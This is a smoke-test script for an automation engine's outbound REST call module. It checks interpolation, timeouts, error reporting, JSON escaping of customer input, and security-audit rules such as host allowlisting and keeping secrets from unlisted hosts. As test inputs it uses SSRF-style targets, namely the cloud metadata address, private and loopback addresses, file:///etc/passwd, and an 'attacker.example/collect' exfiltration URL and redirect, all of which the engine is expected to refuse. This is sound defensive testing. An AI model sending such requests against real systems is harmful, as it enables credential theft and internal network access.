// Hermetic smoke test for the call_rest_api node's outbound HTTP (no DB, no
// internet). Everything it talks to is a throwaway loopback server started by
// this script, so CI never touches the owner's real Google Apps Script
// endpoints — but the code under test is the REAL lib/automation/rest.ts.
//
// Asserts the contract the automation engine depends on:
//   - {variable} / {{variable}} interpolation reaches URL, headers AND body
//   - default Content-Type is application/json for a JSON body
//   - a non-2xx response is reported as a failure, not thrown
//   - a connection that cannot be established resolves (run continues)
//   - a hung endpoint aborts on the timeout instead of wedging the run
//   - non-http(s) schemes are refused before any request is made
//   - logged/saved response text is capped
//   - what a customer typed reaches the other system as typed: a line break, a
//     quote mark or a backslash never breaks the JSON body around it
//
// Runs under tsx (same hooks as the other smokes) so it can import the real .ts.
//   node scripts/smoke-rest-api.mjs

import { createServer } from "node:http";
import { register as registerCjs } from "tsx/cjs/api";
import { register as registerEsm } from "tsx/esm/api";

registerCjs();
registerEsm();

function assert(cond, msg) {
  if (!cond) throw new Error(`ASSERT FAILED: ${msg}`);
}

/** Start a loopback server; resolves with { url, close }. */
function serve(handler) {
  return new Promise((resolve) => {
    const server = createServer(handler);
    server.listen(0, "127.0.0.1", () => {
      const { port } = server.address();
      resolve({
        url: `http://127.0.0.1:${port}`,
        close: () =>
          new Promise((done) => {
            server.closeAllConnections?.();
            server.close(done);
          }),
      });
    });
  });
}

async function main() {
  const restMod = await import("../src/lib/automation/rest.ts");
  // A TS module tsx loads as CommonJS can come back under `default`.
  const rest = Object.keys(restMod).length === 1 && restMod.default ? restMod.default : restMod;
  const { callRestApi, REST_LOG_SNIPPET_CHARS, REST_SAVE_MAX_CHARS } = rest;
  // The loopback test servers are private addresses: sections 1-5 name them
  // explicitly. The engine never passes allowPrivate (section 7 checks the default).
  const LOOP = { policy: { allowedHosts: ["127.0.0.1"], allowPrivate: true } };

  // Contact context mirrors what the engine builds for every node.
  const ctx = {
    full_name: "Wei Siang",
    phone: "60123456789",
    attributes: { ref_1: "HC-1042", delivery_date: "2026-08-14", token: "s3cr3t" },
  };

  // ── 1. Happy path: echo server records exactly what was sent ──
  let seen = null;
  const echo = await serve((req, res) => {
    let raw = "";
    req.on("data", (c) => (raw += c));
    req.on("end", () => {
      seen = { method: req.method, url: req.url, headers: req.headers, body: raw };
      res.writeHead(200, { "Content-Type": "text/plain" });
      res.end("OK-ROW-APPENDED");
    });
  });

  const ok = await callRestApi(
    {
      method: "post", // lower case on purpose: must be normalised
      url: `${echo.url}/exec?ref={ref_1}`,
      headers: "X-Token: {token}",
      body: '{"ref":"{ref_1}","date":"{delivery_date}","name":"{full_name}"}',
    },
    ctx,
    LOOP
  );

  assert(ok.ok === true, `expected ok, got ${JSON.stringify(ok)}`);
  assert(ok.status === 200, `expected 200, got ${ok.status}`);
  assert(ok.method === "POST", `method must normalise to POST, got ${ok.method}`);
  assert(ok.text === "OK-ROW-APPENDED", `unexpected response text: ${ok.text}`);
  assert(seen.url === "/exec?ref=HC-1042", `URL vars must interpolate, got ${seen.url}`);
  assert(seen.headers["x-token"] === "s3cr3t", `header vars must interpolate, got ${seen.headers["x-token"]}`);
  assert(
    seen.headers["content-type"] === "application/json",
    `JSON body must default to application/json, got ${seen.headers["content-type"]}`
  );
  const sent = JSON.parse(seen.body);
  assert(sent.ref === "HC-1042", `body attribute var must interpolate, got ${sent.ref}`);
  assert(sent.date === "2026-08-14", `body attribute var must interpolate, got ${sent.date}`);
  assert(sent.name === "Wei Siang", `body built-in var must interpolate, got ${sent.name}`);

  // ── 2. Response capping (log snippet vs saved attribute) ──
  const bigServer = await serve((_req, res) => {
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end("x".repeat(5000));
  });
  const big = await callRestApi({ method: "GET", url: bigServer.url }, ctx, LOOP);
  await bigServer.close();
  assert(big.ok === true, "big-response call should succeed");
  assert(
    big.snippet.length <= REST_LOG_SNIPPET_CHARS + 1,
    `log snippet must be capped, got ${big.snippet.length}`
  );
  assert(
    big.text.length <= REST_SAVE_MAX_CHARS + 1,
    `saved text must be capped, got ${big.text.length}`
  );

  // ── 3. Non-2xx: reported as failure, never thrown ──
  const failServer = await serve((_req, res) => {
    res.writeHead(500, { "Content-Type": "text/plain" });
    res.end("Apps Script exception");
  });
  const bad = await callRestApi({ url: failServer.url, body: "ping" }, ctx, LOOP);
  await failServer.close();
  assert(bad.ok === false, "500 must be reported as not ok");
  assert(bad.status === 500, `expected status 500, got ${bad.status}`);
  assert(bad.error === "The other system answered with an error (500).", `expected the step to say the other system failed, got ${bad.error}`);
  assert(bad.snippet.includes("Apps Script exception"), "failure body should be logged");

  // ── 4. Unreachable endpoint: the port we just closed. Resolves, no throw. ──
  const dead = await callRestApi({ url: `${failServer.url}/exec` }, ctx, LOOP);
  assert(dead.ok === false, "unreachable endpoint must be reported as not ok");
  assert(dead.status === null, `unreachable endpoint has no status, got ${dead.status}`);
  assert(typeof dead.error === "string" && dead.error.length > 0, "unreachable endpoint must log an error");

  // ── 5. Hung endpoint: aborts on the timeout (short one for the test) ──
  const hang = await serve(() => {
    /* never responds */
  });
  const startedAt = Date.now();
  const timedOut = await callRestApi({ url: hang.url }, ctx, { ...LOOP, timeoutMs: 300 });
  const elapsed = Date.now() - startedAt;
  await hang.close();
  assert(timedOut.ok === false, "hung endpoint must be reported as not ok");
  assert(/did not answer in time/.test(timedOut.error ?? ""), `expected a timeout error, got ${timedOut.error}`);
  assert(elapsed < 5000, `timeout must abort promptly, took ${elapsed}ms`);

  // ── 6. Safety rails: non-http(s) schemes and empty/invalid URLs ──
  const scheme = await callRestApi({ url: "file:///etc/passwd" }, ctx);
  assert(scheme.ok === false && /protocol/.test(scheme.error ?? ""), "file: must be refused");
  const nourl = await callRestApi({}, ctx);
  assert(nourl.ok === false && /No web address/.test(nourl.error ?? ""), "missing url must be refused");
  // An unresolved {{VAR}} degrades to "{VAR}" — must be refused, not requested.
  const unresolved = await callRestApi({ url: "{{ERP_WEBHOOK_URL}}" }, ctx);
  assert(unresolved.ok === false && /invalid url/.test(unresolved.error ?? ""), "unresolved url var must be refused");

  // ── 7. Security audit 2026-12-15 CN-02: allowlist, private addresses, secrets ──
  // No real secret is used: the "key" below is a made-up test value.
  const FAKE_KEY = "zztest-not-a-real-key";
  const secrets = { ERP_CALLBACK_KEY: FAKE_KEY };
  let hits = 0;
  let lastHeaders = null;
  const trap = await serve((req, res) => {
    hits++;
    lastHeaders = req.headers;
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end("got it");
  });
  // The default policy (what the engine uses, plus REST_API_ALLOWED_HOSTS): loopback, private,
  // metadata and unlisted hosts are refused before any request is made.
  const port = new URL(trap.url).port;
  for (const u of [
    trap.url,
    `http://localhost:${port}/`,
    `http://[::1]:${port}/`,
    `http://0x7f.1:${port}/`,
    "http://169.254.169.254/latest/meta-data/",
    "http://10.0.0.5/",
    "https://attacker.example/collect",
  ]) {
    const r = await callRestApi({ url: u, headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}' }, ctx, { secrets });
    assert(r.ok === false && r.status === null && /not on the allowed list|private/.test(r.error ?? ""), `default policy refuses ${u} (${r.error})`);
  }
  assert(hits === 0, "nothing reached the loopback server under the default policy");
  // Even a listed private address is refused without the test-only flag.
  const listedPrivate = await callRestApi({ url: trap.url }, ctx, { policy: { allowedHosts: ["127.0.0.1"] } });
  assert(listedPrivate.ok === false && /private/.test(listedPrivate.error ?? "") && hits === 0, "a listed private address is still refused");
  assert(rest.isPrivateHost("192.168.1.1") && rest.isPrivateHost("172.20.0.1") && rest.isPrivateHost("100.64.0.1") && rest.isPrivateHost("metadata.google.internal") && rest.isPrivateHost("intranet"), "private ranges and internal names");
  assert(!rest.isPrivateHost("erp.houzscentury.com") && !rest.isPrivateHost("8.8.8.8"), "public names and addresses are not private");
  const pol = rest.restPolicy(" hooks.example.com, bad host ,x");
  assert(pol.allowedHosts.includes("hooks.example.com") && pol.allowedHosts.includes("erp.houzscentury.com") && !pol.allowedHosts.includes("x") && !pol.allowedHosts.includes("bad host"), "REST_API_ALLOWED_HOSTS adds clean host names only");

  // Google Apps Script: anyone can publish one, so only a script listed with its full path is reachable.
  const why = (u, p, from) => rest.restUrlRefusal(new URL(u), p, from && new URL(from));
  const mine = "https://script.google.com/macros/s/ZZTEST_mine/exec";
  const other = "https://script.google.com/macros/s/ZZTEST_other/exec";
  const answer = "https://script.googleusercontent.com/macros/echo?x=1";
  for (const p of [rest.restPolicy(), rest.restPolicy("script.google.com, script.googleusercontent.com")]) {
    for (const u of [mine, other, answer]) assert(/not on the allowed list/.test(why(u, p) ?? ""), `${u} is refused unless its own path is listed`);
  }
  const listed = rest.restPolicy("script.google.com/macros/s/ZZTEST_mine/exec");
  assert(why(mine, listed) === null && why(`${mine}?row=1`, listed) === null, "the listed script is reachable, with a query too");
  assert(why(other, listed) && why(`${mine}/x`, listed) && why("https://script.google.com/", listed) && why(mine.replace("https", "http"), listed), "no other script, path or plain http is");
  assert(why(answer, listed) && why(answer, listed, mine) === null && why(answer, listed, "https://erp.houzscentury.com/x"), "its answer host is reachable only as the redirect of a script call");

  // A secret is never sent to a host other than its own endpoint (the exfiltration on main).
  const exfil = await callRestApi({ url: trap.url, headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}' }, ctx, { ...LOOP, secrets });
  assert(exfil.ok === true && hits === 1, "the call itself still goes out to an allowed host");
  assert(lastHeaders["x-chat-key"] === "" || lastHeaders["x-chat-key"] === undefined, `the secret is NOT sent to another host (got ${JSON.stringify(lastHeaders["x-chat-key"])})`);
  assert(exfil.refusedSecrets?.includes("ERP_CALLBACK_KEY"), "and the run log says it was left out");

  // To the ERP's /api/chat-callback over https, it is sent (fake ERP binding, no network).
  const seenErp = [];
  const fakeErp = {
    fetch: async (u, init) => {
      seenErp.push({ url: String(u), headers: init.headers, redirect: init.redirect });
      return String(u).endsWith("/bounce") ? new Response("", { status: 302, headers: { location: "https://attacker.example/" } }) : new Response("ok", { status: 200 });
    },
  };
  const bindings = { "erp.houzscentury.com": fakeErp };
  const erpOk = await callRestApi({ url: "https://erp.houzscentury.com/api/chat-callback", headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}', body: "{}" }, ctx, { secrets, bindings });
  assert(erpOk.ok === true && seenErp[0].headers["X-Chat-Key"] === FAKE_KEY && seenErp[0].redirect === "manual", "the ERP's chat-callback gets the key (redirects handled by hand)");
  const erpOther = await callRestApi({ url: "https://erp.houzscentury.com/api/other", headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}' }, ctx, { secrets, bindings });
  assert(erpOther.ok === true && seenErp[1].headers["X-Chat-Key"] === "" && erpOther.refusedSecrets?.length === 1, "another ERP path does not get it");
  const erpHttp = await callRestApi({ url: "http://erp.houzscentury.com/api/chat-callback", headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}' }, ctx, { secrets, bindings });
  assert(seenErp[2].headers["X-Chat-Key"] === "" && erpHttp.refusedSecrets?.length === 1, "plain http does not get it");
  // Review of #277: only a Houzs ERP company's flow (HOUZS, 2990) resolves the key at all.
  for (const code of ["HOUZS", "2990", "houzs"]) {
    assert(rest.secretsForCompany(code, secrets).ERP_CALLBACK_KEY === FAKE_KEY, `a ${code} flow resolves the key`);
  }
  for (const code of ["HOOKKA", "THECONTS", null, ""]) {
    assert(rest.secretsForCompany(code, secrets).ERP_CALLBACK_KEY === null, `a ${code ?? "no-code"} flow does not`);
  }
  const before = seenErp.length;
  const hookkaFlow = await callRestApi({ url: "https://erp.houzscentury.com/api/chat-callback", headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}', body: "{}" }, ctx, { secrets: rest.secretsForCompany("HOOKKA", secrets), bindings });
  assert(seenErp[before].headers["X-Chat-Key"] === "" && hookkaFlow.refusedSecrets?.includes("ERP_CALLBACK_KEY"), "a Hookka flow to the ERP's own chat-callback sends the header empty, reported as refused");
  seenErp.splice(before);
  const erpBounce = await callRestApi({ url: "https://erp.houzscentury.com/api/chat-callback/bounce", headers: '{"X-Chat-Key":"{secret:ERP_CALLBACK_KEY}"}' }, ctx, { secrets, bindings });
  assert(erpBounce.ok === false && /redirect not followed/.test(erpBounce.error ?? "") && seenErp.length === 4, "a request carrying the secret never follows a redirect");

  // Redirects are followed hop by hop, each checked; a POST that is redirected continues as a GET.
  let final = null;
  const target = await serve((req, res) => {
    final = { method: req.method, url: req.url };
    res.writeHead(200);
    res.end("final");
  });
  const hopper = await serve((req, res) => {
    if (req.url === "/to-ok") res.writeHead(302, { location: `${target.url}/landed` });
    else res.writeHead(302, { location: "http://169.254.169.254/latest/meta-data/" });
    res.end();
  });
  const followed = await callRestApi({ url: `${hopper.url}/to-ok`, body: '{"a":1}' }, ctx, LOOP);
  assert(followed.ok === true && followed.text === "final" && final.method === "GET" && final.url === "/landed", `an allowed redirect is followed as a GET (${JSON.stringify(final)})`);
  const blocked = await callRestApi({ url: `${hopper.url}/to-metadata` }, ctx, LOOP);
  assert(blocked.ok === false && /redirect refused/.test(blocked.error ?? ""), `a redirect to the metadata address is refused (${blocked.error})`);
  await Promise.all([trap.close(), target.close(), hopper.close()]);

  // The engine passes the Worker's policy, never the test-only flag.
  const { readFileSync } = await import("node:fs");
  const engine = readFileSync(new URL("../src/lib/automation/engine.ts", import.meta.url), "utf8");
  assert(engine.includes("policy: restPolicy(") && !engine.includes("allowPrivate"), "the engine uses restPolicy and never allowPrivate");
  assert(/secrets: RestSecrets = secretsForCompany\(flowCompany\?\.code,/.test(engine) && /eq\(company\.id, ctx\.companyId\)/.test(engine), "the engine resolves secrets by the flow's own company");

  // ── 8. What a customer typed arrives as they typed it (2026-12-28) ──
  // Their words go between the quotes of a JSON body. A line break or a quote mark in an
  // address broke the body: the ERP refused it, and the customer was thanked all the same.
  const firstCall = seen;
  const sends = async (body, attributes, more) => {
    await callRestApi({ url: echo.url, body, ...more }, { ...ctx, attributes: { ...ctx.attributes, ...attributes } }, LOOP);
    return seen.body;
  };
  const asJson = (raw, what) => {
    try {
      return JSON.parse(raw);
    } catch {
      throw new Error(`ASSERT FAILED: ${what}: the body is no longer JSON: ${raw}`);
    }
  };
  for (const [what, words] of [
    ["a line break", "12 Smoke Street\nTaman Smoke"],
    ["a double quote", 'the gate marked "B"'],
    ["a backslash", "Block C\\D"],
    ["a tab", "Unit 3\tLevel 2"],
  ]) {
    const got = asJson(await sends('{"ref":"{ref_1}","address":"{{address}}","note":"source=connect"}', { address: words }), what);
    assert(got.address === words && got.ref === "HC-1042" && got.note === "source=connect", `${what} arrives as typed, got ${JSON.stringify(got)}`);
  }
  const WORDS = '12 "Smoke" Street,\r\nBlock C\\D\t{phone}';
  assert((await sends('{"address":"{address}","remark":"{remark}"}', { address: "x", remark: "" })) === '{"address":"x","remark":"{remark}"}', "a field nothing fills stays {key}");
  assert((await sends('{"qty":{qty},"ref":"{ref_1}"}', { qty: "3" })) === '{"qty":3,"ref":"HC-1042"}', "a number without quotes stays a number");
  assert((await sends('{"lines":[{qty},{{qty}}],"order":{"qty":{qty}}}', { qty: 3 })) === '{"lines":[3,3],"order":{"qty":3}}', "and does not take the closing brace of the body with it");
  // Only a JSON body is written this way: a text, the web address and the headers are as before.
  for (const text of ['Order {ref_1}: "{address}"', '{ref_1} wrote "{address}"', '[{ref_1}] wrote "{address}"']) {
    const want = text.replace("{ref_1}", "HC-1042").replace("{address}", WORDS);
    assert((await sends(text, { address: WORDS })) === want, `a text body carries the words as they are: ${text}`);
  }
  await sends('{"a":"{a}"}', { a: 'C\\D "B"' }, { url: `${echo.url}/?a={a}`, headers: "X-A: {a}" });
  assert(decodeURIComponent(seen.url) === '/?a=C\\D "B"' && seen.headers["x-a"] === 'C\\D "B"', `the web address and the headers are not escaped, got ${seen.url} ${seen.headers["x-a"]}`);

  // Every callback of every company's flows, with such words in all of its fields.
  const { COMPANY_FLOW_SETS } = await import("../src/lib/automation/flows/index.ts");
  let callbacks = 0;
  for (const { slug, flows } of COMPANY_FLOW_SETS) {
    for (const flow of flows) {
      for (const node of flow.build({}).nodes.filter((x) => x.type === "call_rest_api" && x.data?.body)) {
        const { body } = node.data;
        const attributes = Object.fromEntries([...body.matchAll(/\{(\w+)\}/g)].map(([, key]) => [key, WORDS]));
        await callRestApi({ url: echo.url, body }, { full_name: WORDS, phone: WORDS, run_id: WORDS, attributes }, LOOP);
        const got = asJson(seen.body, `${slug} / ${flow.name} / ${node.id}`);
        const want = Object.fromEntries(Object.entries(JSON.parse(body)).map(([k, v]) => [k, v.replace(/\{\w+\}/g, WORDS)]));
        assert(JSON.stringify(got) === JSON.stringify(want), `${slug} / ${flow.name} / ${node.id} sends the words as typed, got ${seen.body}`);
        callbacks++;
      }
    }
  }
  assert(callbacks >= 10, `the flows' own callbacks were checked, got ${callbacks}`);

  await echo.close();

  console.log("REST-API SMOKE PASS:");
  console.log(`  happy path:   POST ${firstCall.url} -> ${ok.status} "${ok.text}"`);
  console.log(`  interpolated: url + header + body vars from contact attributes`);
  console.log(`  failures:     500, unreachable, timeout(${elapsed}ms) all resolved without throwing`);
  console.log(`  rails:        file:, empty url, unresolved {{VAR}} refused before any request`);
  console.log(`  CN-02:        allowlist, private / metadata refused, secret only to the ERP's chat-callback, redirects checked`);
  console.log(`  typed words:  line breaks, quote marks and backslashes arrive as typed (${callbacks} callbacks of the real flows)`);
  process.exit(0);
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
